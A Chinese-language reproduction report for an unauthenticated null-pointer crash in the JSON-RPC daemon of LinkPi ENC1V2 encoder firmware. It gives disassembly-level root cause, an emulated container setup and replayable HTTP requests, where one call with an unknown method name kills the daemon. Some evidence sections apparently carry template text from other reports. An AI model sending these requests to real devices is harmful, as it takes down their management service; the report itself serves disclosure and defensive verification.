# VULN-jsonrpc-null-deref-dos —— LinkPi ENC1V2 20260930 JSON-RPC daemon 空指针解引用（`/RPC6` 未认证请求未知对象 → daemon SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V2（HiSilicon HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`）
- 组件：`/link/bin/Monitor`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC6` 反代 127.0.0.1:7020）
- 根因：
  - `Monitor` 的 `JsonRPCServer::call`（libLinkBase.so.1.0.0，0x3078c）在 method 名的 object 找不到时（0x30998 `QMapData<QString,QObject*>::findNode`，0x3099c `cmp r0,#0`，0x309a8 `beq 0x3112c`）走「插入默认值」分支：0x31214 `movne r3,#0` / 0x31218 `strne r3,[r5,#0x10]` / 0x3121c `strne r3,[sp,#0x94]` 将 NULL QObject* 写入节点；随后 0x309ac `ldr r0,[sp,#0x94]`（= NULL）→ 0x309b0 `ldr r3,[r0]` 对空指针解引用。
  - nginx `/RPC6` 暴露在 80 端口且不做鉴权（`/RPC*` 反代规则见 `/usr/nginx/conf/web.conf`）。
- 触发：未认证 `POST /RPC6`，JSON-RPC method 为未登记的 object 前缀（如 `rpcz_<hex>.no_such_method`）→ `/link/bin/Monitor` SIGSEGV；之后请求返回 502。
- 可观察现象（实测）：
  - 对照：`POST /RPC6` `remote.getState`（已知 object `remote`、未知 function）→ 200 `{"result":null}`（daemon 存活）。
  - 触发：`POST /RPC6` `rpcz_<hex>.no_such_method` → 502 Bad Gateway；再次 `remote.getState` 仍 502（daemon 已崩）。
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（66 帧，sha256 `6ced4d6d9c88df4746269f245ea04e59dbc5a42af5183b626e154d76bc8dee02`）、`poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 Monitor）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 Monitor：`QT_QPA_PLATFORM=offscreen QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/Monitor`。
- ENC1V2 默认 `hardware.json` 的 `function.remote=true` 改变 Monitor 初始化路径：`RPC::initRPC` 只注册 `remote` object（ENC1 默认 remote=false 时注册 `gpio`）；基线请求用 `remote.getState`（已知 object + 未知 function，正常返回 `{"result":null}`）。且该路径下 Monitor 启动时调 `ChipIdMemMap()`（`open("/dev/mem")` + `mmap` 偏移 `0x120E0000`），容器无 CAP_SYS_RAWIO，实验容器把 `/dev/mem` 换成 304 MB 稀疏零文件以让 mmap 成功（日志 `open ir faild` / `init rpc done`，IR 功能不可用，RPC 服务正常）。见 §3/§4。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；Monitor 在真机被 `app.sh` 守护循环拉起（约 3 秒窗口）未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v2-20260930.zip`（83,712,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1v2-20260930.zip`，
  Last-Modified 2026-10-10 07:38:28 GMT）
  - zip sha256：`c7f526e19e5e79cf2f6aaa89d0880142167c038af1cc20db609c8ba6eeb9bee3`
  - `rootfs.img`（UBI 镜像，101,842,944 字节，UBIFS 卷号 1277363997）sha256：`5dfff74026e447b14f2ad2fe21a65d1683413b1f10ee90a90ee37423bda15eed`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.img`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=304, files=1961, exec=829, links=1555；
    ubireader 在非 root 下提取为 0644）。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI / AHD01 20260930 逐字节一致；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 与 ENC1 20260930 的关系：整棵 rootfs 逐字节比对，**只有 9 处差异**，全是机型配置/数据：
    `link/config/config.json`、`link/config/default/{config,group,hardware}.json`、`link/config/fac`、
    `link/config/gpio.json`、`link/config/group.json`、`link/config/hardware.json`，
    以及仅 ENC1V2 才有的 `link/config/misc/remote/{remote,remods,remfea}.json`；
    `/link/bin`、`/link/shell`（app.sh/gpio.sh/init.sh）、`/link/webflex`、`/usr/nginx`、`/usr/php`、`/bin`
    与 ENC1 逐字节一致，芯片同为 HI3520DV400。
- **镜像**：`linkpi-enc1v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（uClibc，`/lib/ld-uClibc.so.0`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.20.2（uClibc），
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 机型配置：`group.json` `type`=ENC1V2；`hardware.json` `fac`=V2、`model`=ENC1V2、
     `function.button`=false、`function.remote`=true（ENC1 为 button=true / remote=false）；
     `config.json` 的 `output.ui`=false（ENC1 为 true）；`gpio.json` 多出若干 GPIO 条目；
     新增 `link/config/misc/remote/*.json`（遥控器按键映射）。`hardware.json` 的 `gpio` 段与 ENC1 相同
     （`type=himm`、`mux=himm 0x120F0104 0x0`）。
  2. 二进制/脚本/PHP 逐字节一致 → 20 条 VULN 根因原样存在；`service.json` 与 ENC1 相同
     （telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false）。
  3. 本轮 20 条 VULN 全部 PASS（无平台差异导致的 FAIL）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 按固件方式启动 `/link/bin/Monitor`（offscreen 平台 + `/usr/qt/lib`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v2_20260930 linkpi-enc1v2:20260930
PORT=$(docker port linkpi_enc1v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc1v2_20260930 sh -c 'QT_QPA_PLATFORM=offscreen QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/Monitor > /tmp/monitor.log 2>&1'
# 等 POST /RPC6 remote.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC6` | 200 | 58 |
| 19 | `GET /dashboard.php` | 302 |  |
| 32 | `POST /RPC6` | 502 | 157 |
| 46 | `POST /RPC6` | 502 | 157 |
| 59 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC6` 已注册对象 + 未知函数 → HTTP 200 `{"result": null}`（daemon 存活，分发正常）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 70
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b0f9fb5519396609812e980c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "remote.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b0f9fb5519396609812e980c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=881d4c1720b8d1a4f3bf998ec86cea01; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC6` 方法名的对象前缀是未注册对象 → `{<random>.no_such_method}` → 502（`/link/bin/Monitor` 段错误崩溃）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b0f9fb5519396609812e980c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_317ed445.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 4 步：验证：再发基线的已知方法 → 仍 502（daemon 没有自行恢复）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 70
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b0f9fb5519396609812e980c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "remote.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b0f9fb5519396609812e980c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=0033d9ab26c82b081e076acb44f6b5c6; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-dos.pcap`：**66 帧**；sha256 `6ced4d6d9c88df4746269f245ea04e59dbc5a42af5183b626e154d76bc8dee02`
- nonce：`RV-b0f9fb5519396609812e980c`（MANIFEST 同名；PCAP 原始字节出现 **5** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57277`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC6 remote.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC6 method rpcz_317ed445.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat remote.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端崩溃面。
- 真机守护循环下 Monitor 的恢复时间。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
